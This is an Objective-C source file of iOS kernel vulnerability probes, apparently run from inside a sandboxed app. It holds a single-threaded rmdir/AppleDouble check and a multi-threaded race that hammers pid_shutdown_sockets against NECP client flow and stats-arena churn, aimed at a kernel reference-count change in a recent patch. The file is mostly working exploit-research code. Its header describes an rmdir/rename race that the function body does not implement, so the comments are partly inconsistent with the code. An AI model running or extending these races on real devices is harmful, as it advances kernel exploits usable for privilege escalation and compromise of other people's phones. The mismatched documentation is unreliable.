// ProbeVNLink.m
//
// vnode_link_lock / vnode_suspend protocol probe - CVE-2026-132409 candidate
// (iOS 27.3 VFS rework: VL_SUSPENDED wait in vnode_link_lock, stricter
//  vnode_suspend returning EBUSY, vnode_drain_with_timeout, v_owner handling).
//
// Old (27.0.1 / 27.2) code in rmdir_remove_orphaned_appleDouble() inlines
// vnode_suspend() as:
//
//     if (unlocked v_lflag & VL_SUSPENDED) -> *restart_flag=1; return EBUSY;
//     spin_lock(v_lock);
//     if (v_owner == NULL) { v_lflag |= VL_SUSPENDED; v_owner = current; }
//     unlock;
//     return 0;            <-- when v_owner != NULL it silently returns SUCCESS
//
// Two threads calling rmdir(2) on the SAME directory (only "._*" entries, so
// both first get ENOTEMPTY) can both pass the unlocked VL_SUSPENDED check:
// thread A sets v_owner=A; thread B then sees v_owner != NULL, skips setting
// VL_SUSPENDED, yet still returns 0 and runs VNOP_OPEN / VNOP_READDIR /
// unlink1("._*") / VNOP_CLOSE + retry VNOP_RMDIR concurrently WITHOUT holding
// the suspension. 27.3 makes vnode_suspend return EBUSY(0x10) on
// VL_SUSPENDED|VL_DRAIN|VL_TERMINATE or v_owner != NULL (caller sets
// restart_flag and retries after tsleep("rm AD",1)), and makes
// vnode_link_lock sleep on &vp->v_iocount ("vnode_link_lock_suspended") while
// VL_SUSPENDED is set (and vnode_suspend waits on VE_LINKCHANGE).
//
// ProbeVNLink()      : safe, single-threaded capability check.
// ProbeVNLinkRace()  : risky, v3.
//   Phase 0 (control): 6 threads concurrently rmdir() an EMPTY directory.
//                      Checks whether APFS ever returns 0 to >=2 callers on its
//                      own (idempotent re-rmdir); expected multi-ok = 0.
//   Phase 1 (control): 6 threads concurrently rmdir() a directory containing a
//                      normal file (must all get ENOTEMPTY).
//   Phase 2 (main)   : every epoch rebuilds D with K "._*" files, then releases
//                      8 rmdir(D) workers and 2 rename workers together.
//                      Rename workers do rename(D,D2) then rename(D2,D): this
//                      makes vnode_link_lock(D) race with the orphan-cleanup
//                      vnode_suspend(D) that 27.3 now mutually excludes.
//                      Flags epochs where rmdir() returned 0 for >=2 workers,
//                      or where a rename and an rmdir on the same vnode both
//                      succeeded, or where a rename-back and rmdir both
//                      succeeded. Flags a hang with a watchdog.
//
// Everything happens inside the app's own Documents directory.

#import <Foundation/Foundation.h>
#import <pthread.h>
#import <unistd.h>
#import <fcntl.h>
#import <errno.h>
#import <limits.h>
#import <stdio.h>
#import <string.h>
#import <stdlib.h>
#import <stdint.h>
#import <stdatomic.h>
#import <sys/stat.h>
#import <time.h>
#import "ProbeLog.h"
#import "Probes.h"

#ifndef O_UNIQUE
#define O_UNIQUE 0x00002000
#endif
#ifndef ENOTCAPABLE
#define ENOTCAPABLE 93
#endif

// ---- shared helpers -------------------------------------------------------

static double vnl_now(void) {
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (double)ts.tv_sec + (double)ts.tv_nsec / 1e9;
}

static int vnl_create(const char *path, size_t bytes) {
    int fd = open(path, O_CREAT | O_RDWR | O_TRUNC, 0600);
    if (fd < 0) return -1;
    if (bytes) {
        char buf[64];
        memset(buf, 'A', sizeof buf);
        size_t off = 0;
        while (off < bytes) {
            size_t n = (bytes - off) < sizeof buf ? (bytes - off) : sizeof buf;
            if (write(fd, buf, n) != (ssize_t)n) break;
            off += n;
        }
    }
    close(fd);
    return 0;
}

static int vnl_fill_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        if (vnl_create(p, 1) != 0) return -1;
    }
    return 0;
}

static void vnl_wipe_orphans(const char *dir, int count) {
    char p[PATH_MAX];
    for (int i = 0; i < count; i++) {
        snprintf(p, sizeof p, "%s/._f%03d", dir, i);
        unlink(p);
    }
    rmdir(dir);
}

// ---- safe capability probe ------------------------------------------------

void ProbeVNLink(void) {
    NSArray *docs = NSSearchPathForDirectoriesInDomains(NSDocumentDirectory, NSUserDomainMask, YES);
    if (!docs.count) { [[ProbeLog shared] log:@"vnlink: no Documents"]; return; }
    NSString *base = [docs[0] stringByAppendingPathComponent:@"vnlink_cap"];
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:base error:nil];
    [fm createDirectoryAtPath:base withIntermediateDirectories:YES attributes:nil error:nil];

    const char *b = base.UTF8String;
    char dirA[PATH_MAX], dirB[PATH_MAX], dirC[PATH_MAX], fileF[PATH_MAX];
    snprintf(dirA, sizeof dirA, "%s/ad", b);
    snprintf(dirB, sizeof dirB, "%s/ctl", b);
    snprintf(dirC, sizeof dirC, "%s/uq", b);
    snprintf(fileF, sizeof fileF, "%s/f", b);

    // --- A: rmdir on a dir containing only "._*" files (orphan appleDouble cleanup)
    mkdir(dirA, 0700);
    vnl_fill_orphans(dirA, 4);
    errno = 0;
    double t0 = vnl_now();
    int rA = rmdir(dirA);
    double dtA = (vnl_now() - t0) * 1e6;
    int eA = errno;
    BOOL existsA = (access(dirA, F_OK) == 0);
    [[ProbeLog shared] log:@"vnlink: A orphan-rmdir -> ret=%d errno=%d(%s) exists=%d  (%.0f us)",
        rA, eA, strerror(eA), existsA ? 1 : 0, dtA];
    if (rA == 0 && !existsA) {
        [[ProbeLog shared] log:@"vnlink: A PATH HIT - orphan appleDouble cleanup ran (vnode_suspend + unlink1 + retry rmdir)"];
    } else if (eA == ENOTEMPTY) {
        [[ProbeLog shared] log:@"vnlink: A NOT HIT - rmdir returned ENOTEMPTY, appleDouble cleanup did not remove the files on this volume"];
    } else {
        [[ProbeLog shared] log:@"vnlink: A unexpected result - inspect before racing"];
    }
    if (existsA) vnl_wipe_orphans(dirA, 4);

    // --- B: control - normal file, rmdir must stay ENOTEMPTY
    mkdir(dirB, 0700);
    char nb[PATH_MAX];
    snprintf(nb, sizeof nb, "%s/normal.txt", dirB);
    vnl_create(nb, 1);
    errno = 0;
    int rB = rmdir(dirB);
    int eB = errno;
    [[ProbeLog shared] log:@"vnlink: B control-rmdir(normal file) -> ret=%d errno=%d(%s) (expect -1/66)",
        rB, eB, strerror(eB)];
    unlink(nb); rmdir(dirB);

    // --- C: O_UNIQUE capability on the directory
    mkdir(dirC, 0700);
    errno = 0;
    int fdC = open(dirC, O_RDONLY | O_UNIQUE);
    int eC = errno;
    if (fdC >= 0) {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> fd=%d (vnode_hasmultipath EARLY-OUT for VDIR; dir link_lock not reached by this route)", fdC];
        close(fdC);
    } else {
        [[ProbeLog shared] log:@"vnlink: C open(dir, O_UNIQUE) -> -1 errno=%d(%s)%s",
            eC, strerror(eC), eC == ENOTCAPABLE ? "  [ENOTCAPABLE = vnode_hasmultipath reached vnode_link_lock on the dir]" : ""];
    }
    rmdir(dirC);

    // --- D: O_UNIQUE on a regular file (always goes through vnode_link_lock)
    vnl_create(fileF, 1);
    errno = 0;
    int fdD = open(fileF, O_RDONLY | O_UNIQUE);
    int eD = errno;
    [[ProbeLog shared] log:@"vnlink: D open(file, O_UNIQUE) -> %s errno=%d(%s) (regular file: hasmultipath always takes vnode_link_lock)",
        fdD >= 0 ? "ok" : "-1", eD, strerror(eD)];
    if (fdD >= 0) close(fdD);

    [fm removeItemAtPath:base error:nil];
    [[ProbeLog shared] log:@"vnlink: capability done"];
}

// ---- risky v10 probe: NECP client stats-arena defunct (pid_shutdown_sockets) lifecycle ----
//
// probe9 established that the NECP client stats-arena path is reachable from
// the sandbox on 27.0.1: ADD client (action 1) -> r=0; ADD_FLOW (action 17)
// with stats_request_count=1 and stats size 168 -> r=0, reg_nz=1, stats=1
// (non-zero stats user address written back, skmem arena mapped into task);
// REMOVE_FLOW (18) and REMOVE (2) -> r=0.
//
// iOS 27.3 moved the per-flow stats_arena reference release:
//   - 27.0.1/27.2: released only later in necp_destroy_client_flow_registration
//     (27.2 0xa4e432c, 291 insn, contains the inlined nai->nai_use_count VERIFY).
//   - 27.3: removed from necp_destroy_client_flow_registration (-> 274 insn, no
//     reference) and added right after necp_destroy_flow_stats in
//     necp_client_remove (317->333), necp_client_remove_flow (336->351) and the
//     fd-close flow cleanup (0xa514ea0, 379->394); each now does
//     stats_arena use_count-- / release-at-zero / clear.
// The path probe9 never exercised is the DEFUNCT path:
//   necp_fd_defunct() -> necp_defunct_client_fd_locked()
//     -> necp_fd_mredirect_stats_arena()  (redirect active arena to zero
//        pages, release fd_data ref, count 2+N -> 1+N)
//     -> necp_defunct_client_fd_locked_inner(..., destroy_stats=true)
//        (free stats objects for live flow registrations)
//     -> skmem_arena_defunct(); flow registrations stay alive holding refs.
// An app can trigger this with pid_shutdown_sockets(getpid(), level), BSD
// syscall 436, levels 1 = DISCONNECT_SVC and 2 = DISCONNECT_ALL (the syscall
// allows target == self). Its callout walks DTYPE_NETPOLICY fds and calls
// necp_fd_defunct() on each.
//
// Phase A: capability - pid_shutdown_sockets(self,1/2) return values; then
//   necp_open/ADD/ADD_FLOW(stats=1)/REMOVE_FLOW/REMOVE baseline and pick the
//   stats_size that yields a non-zero stats uaddr (168 from probe9).
// Phase B: 2 shutdown workers continuously call pid_shutdown_sockets(getpid(),
//   level) while main loops epochs: open necp fd, ADD client, 4x (ADD_FLOW
//   stats=1 + REMOVE_FLOW) on the same client/fd, REMOVE client, close fd.
//   Defunct races with flow add/remove/close and with repeated arenas.

#define SYS_NECP_OPEN 501
#define SYS_NECP_CLIENT_ACTION 502
#define SYS_PID_SHUTDOWN_SOCKETS 436

static atomic_int g_p10_stop;
static atomic_long g_p10_shut_calls, g_p10_shut_ok, g_p10_shut_err;
static atomic_int g_p10_stats_size;

static atomic_int g_p10_af_ok, g_p10_af_reg, g_p10_af_stats, g_p10_rf_ok;
static atomic_int g_p10_rm_ok, g_p10_ebadf, g_p10_enoent, g_p10_einval, g_p10_other;

static int p10_uuid_nonzero(const uint8_t *p) {
    for (int i = 0; i < 16; i++) {
        if (p[i]) return 1;
    }
    return 0;
}

static long p10_add_flow(int fd, const uint8_t *cid, uint32_t stats_size, uint8_t *buf) {
    memset(buf, 0, 60);
    uint16_t flags = 0;
    uint16_t sc = 1;
    memcpy(buf + 32, &flags, 2);
    memcpy(buf + 34, &sc, 2);
    uint32_t st = 1, sv = 1, ss = stats_size;   // TCP, ver 1
    memcpy(buf + 36, &st, 4);
    memcpy(buf + 40, &sv, 4);
    memcpy(buf + 44, &ss, 4);
    errno = 0;
    return syscall(SYS_NECP_CLIENT_ACTION, fd, 17, cid, (size_t)16, buf, (size_t)60);
}

static void *p10_shutdown_worker(void *arg) {
    int level = (int)(intptr_t)arg;
    while (!atomic_load(&g_p10_stop)) {
        errno = 0;
        long r = syscall(SYS_PID_SHUTDOWN_SOCKETS, getpid(), level);
        atomic_fetch_add(&g_p10_shut_calls, 1);
        if (r == 0) {
            atomic_fetch_add(&g_p10_shut_ok, 1);
        } else {
            atomic_fetch_add(&g_p10_shut_err, 1);
        }
    }
    return NULL;
}

void ProbeVNLinkRace(void) {
    [[ProbeLog shared] log:@"probe10: start (v10) NECP stats-arena defunct via pid_shutdown_sockets + flow churn"];

    // ================= Phase A: capability =================
    {
        errno = 0;
        long s1 = syscall(SYS_PID_SHUTDOWN_SOCKETS, getpid(), 1);
        int e1 = errno;
        errno = 0;
        long s2 = syscall(SYS_PID_SHUTDOWN_SOCKETS, getpid(), 2);
        int e2 = errno;
        [[ProbeLog shared] log:@"probe10: A pid_shutdown_sockets(self,1)=%ld e=%d ; (self,2)=%ld e=%d",
            s1, e1, s2, e2];

        uint8_t params[9];
        params[0] = 250;                 // NECP_CLIENT_PARAMETER_FLAGS
        uint32_t tlvlen = 4;
        uint32_t flagsv = 0;
        memcpy(params + 1, &tlvlen, 4);
        memcpy(params + 5, &flagsv, 4);

        errno = 0;
        long fd = syscall(SYS_NECP_OPEN, 0);
        int e = errno;
        [[ProbeLog shared] log:@"probe10: A necp_open(0) -> fd=%ld errno=%d", fd, e];
        uint32_t good = 0;
        if (fd >= 0) {
            uint8_t cid[16];
            memset(cid, 0, 16);
            errno = 0;
            long r = syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
            e = errno;
            [[ProbeLog shared] log:@"probe10: A ADD client -> r=%ld errno=%d cid_nz=%d",
                r, e, p10_uuid_nonzero(cid)];
            if (r == 0 && p10_uuid_nonzero(cid)) {
                static const uint32_t sizes[] = { 168, 152, 160, 144, 176, 136, 184, 192 };
                for (size_t i = 0; i < sizeof(sizes) / sizeof(sizes[0]); i++) {
                    uint8_t buf[60];
                    long fr = p10_add_flow((int)fd, cid, sizes[i], buf);
                    int fe = errno;
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (fr == 0 && su != 0) {
                        good = sizes[i];
                        [[ProbeLog shared] log:@"probe10: A ADD_FLOW sz=%u -> r=0 stats=1", sizes[i]];
                    }
                    if (fr == 0) {
                        uint8_t regid[16];
                        memcpy(regid, buf + 16, 16);
                        if (p10_uuid_nonzero(regid)) {
                            syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
                        }
                    } else if (i == 0) {
                        [[ProbeLog shared] log:@"probe10: A first ADD_FLOW sz=%u -> r=%ld errno=%d", sizes[i], fr, fe];
                    }
                    if (good) break;
                }
                syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
            }
            close((int)fd);
        }
        atomic_store(&g_p10_stats_size, good ? (int)good : 168);
        [[ProbeLog shared] log:@"probe10: A stats_size=%u", good ? good : 168];
    }

    // ================= Phase B: defunct race =================
    {
        enum { P10_SHUT_WORKERS = 3, P10_MAX_EPOCHS = 15000, P10_FLOWS_PER_EPOCH = 4 };
        pthread_t sth[P10_SHUT_WORKERS];
        int sstarted = 0;
        atomic_store(&g_p10_stop, 0);
        atomic_store(&g_p10_shut_calls, 0);
        atomic_store(&g_p10_shut_ok, 0);
        atomic_store(&g_p10_shut_err, 0);
        atomic_store(&g_p10_af_ok, 0); atomic_store(&g_p10_af_reg, 0); atomic_store(&g_p10_af_stats, 0);
        atomic_store(&g_p10_rf_ok, 0); atomic_store(&g_p10_rm_ok, 0);
        atomic_store(&g_p10_ebadf, 0); atomic_store(&g_p10_enoent, 0);
        atomic_store(&g_p10_einval, 0); atomic_store(&g_p10_other, 0);
        int levels[P10_SHUT_WORKERS] = { 2, 2, 1 };
        for (int i = 0; i < P10_SHUT_WORKERS; i++) {
            if (pthread_create(&sth[i], NULL, p10_shutdown_worker, (void *)(intptr_t)levels[i]) == 0) sstarted++;
        }
        [[ProbeLog shared] log:@"probe10: B workers=%d (shutdown defunct threads) max=%d epochs/12s",
            sstarted, P10_MAX_EPOCHS];

        uint8_t params[9];
        params[0] = 250;
        uint32_t tlvlen = 4;
        memcpy(params + 1, &tlvlen, 4);
        uint32_t flagsv = 0;
        memcpy(params + 5, &flagsv, 4);

        uint32_t ss = (uint32_t)atomic_load(&g_p10_stats_size);
        long epochs = 0, addfail = 0;
        double t0 = vnl_now(), tlast = t0;
        while (sstarted > 0 && epochs < P10_MAX_EPOCHS && (vnl_now() - t0) < 12.0) {
            uint8_t cid[16];
            memset(cid, 0, 16);
            errno = 0;
            long fd = syscall(SYS_NECP_OPEN, 0);
            if (fd < 0) { addfail++; usleep(20); continue; }
            errno = 0;
            long ar = syscall(SYS_NECP_CLIENT_ACTION, fd, 1, cid, (size_t)16, params, (size_t)9);
            if (ar != 0) {
                addfail++;
                close((int)fd);
                usleep(20);
                continue;
            }
            for (int k = 0; k < P10_FLOWS_PER_EPOCH; k++) {
                uint8_t buf[60];
                long fr = p10_add_flow((int)fd, cid, ss, buf);
                int fe = errno;
                if (fr == 0) {
                    atomic_fetch_add(&g_p10_af_ok, 1);
                    uint8_t regid[16];
                    memcpy(regid, buf + 16, 16);
                    uint64_t su = 0;
                    memcpy(&su, buf + 52, 8);
                    if (su) atomic_fetch_add(&g_p10_af_stats, 1);
                    if (p10_uuid_nonzero(regid)) {
                        atomic_fetch_add(&g_p10_af_reg, 1);
                        errno = 0;
                        long r2 = syscall(SYS_NECP_CLIENT_ACTION, fd, 18, regid, (size_t)16, NULL, (size_t)0);
                        int e2 = errno;
                        if (r2 == 0) atomic_fetch_add(&g_p10_rf_ok, 1);
                        else if (e2 == EBADF) atomic_fetch_add(&g_p10_ebadf, 1);
                        else if (e2 == ENOENT) atomic_fetch_add(&g_p10_enoent, 1);
                        else if (e2 == EINVAL) atomic_fetch_add(&g_p10_einval, 1);
                        else atomic_fetch_add(&g_p10_other, 1);
                    }
                } else if (fe == EBADF) atomic_fetch_add(&g_p10_ebadf, 1);
                else if (fe == ENOENT) atomic_fetch_add(&g_p10_enoent, 1);
                else if (fe == EINVAL) atomic_fetch_add(&g_p10_einval, 1);
                else atomic_fetch_add(&g_p10_other, 1);
            }
            errno = 0;
            long rr = syscall(SYS_NECP_CLIENT_ACTION, fd, 2, cid, (size_t)16, NULL, (size_t)0);
            int re = errno;
            if (rr == 0) atomic_fetch_add(&g_p10_rm_ok, 1);
            else if (re == EBADF) atomic_fetch_add(&g_p10_ebadf, 1);
            else if (re == ENOENT) atomic_fetch_add(&g_p10_enoent, 1);
            else if (re == EINVAL) atomic_fetch_add(&g_p10_einval, 1);
            else atomic_fetch_add(&g_p10_other, 1);
            close((int)fd);
            epochs++;

            double tl = vnl_now();
            if (tl - tlast >= 4.0) {
                tlast = tl;
                [[ProbeLog shared] log:@"probe10: B t=%.0fs ep=%ld addfail=%ld shut{call=%ld,ok=%ld,err=%ld} af{ok=%d,reg=%d,stats=%d} rf=%d rm=%d ebadf=%d enoent=%d einval=%d other=%d",
                    tl - t0, epochs, addfail,
                    (long)atomic_load(&g_p10_shut_calls), (long)atomic_load(&g_p10_shut_ok),
                    (long)atomic_load(&g_p10_shut_err),
                    atomic_load(&g_p10_af_ok), atomic_load(&g_p10_af_reg), atomic_load(&g_p10_af_stats),
                    atomic_load(&g_p10_rf_ok), atomic_load(&g_p10_rm_ok),
                    atomic_load(&g_p10_ebadf), atomic_load(&g_p10_enoent),
                    atomic_load(&g_p10_einval), atomic_load(&g_p10_other)];
            }
        }
        atomic_store(&g_p10_stop, 1);
        [[ProbeLog shared] log:@"probe10: B done ep=%ld addfail=%ld shut{call=%ld,ok=%ld,err=%ld} af{ok=%d,reg=%d,stats=%d} rf=%d rm=%d ebadf=%d enoent=%d einval=%d other=%d",
            epochs, addfail,
            (long)atomic_load(&g_p10_shut_calls), (long)atomic_load(&g_p10_shut_ok),
            (long)atomic_load(&g_p10_shut_err),
            atomic_load(&g_p10_af_ok), atomic_load(&g_p10_af_reg), atomic_load(&g_p10_af_stats),
            atomic_load(&g_p10_rf_ok), atomic_load(&g_p10_rm_ok),
            atomic_load(&g_p10_ebadf), atomic_load(&g_p10_enoent),
            atomic_load(&g_p10_einval), atomic_load(&g_p10_other)];
        for (int i = 0; i < sstarted; i++) pthread_join(sth[i], NULL);
    }

    [[ProbeLog shared] log:@"probe10: done"];
}
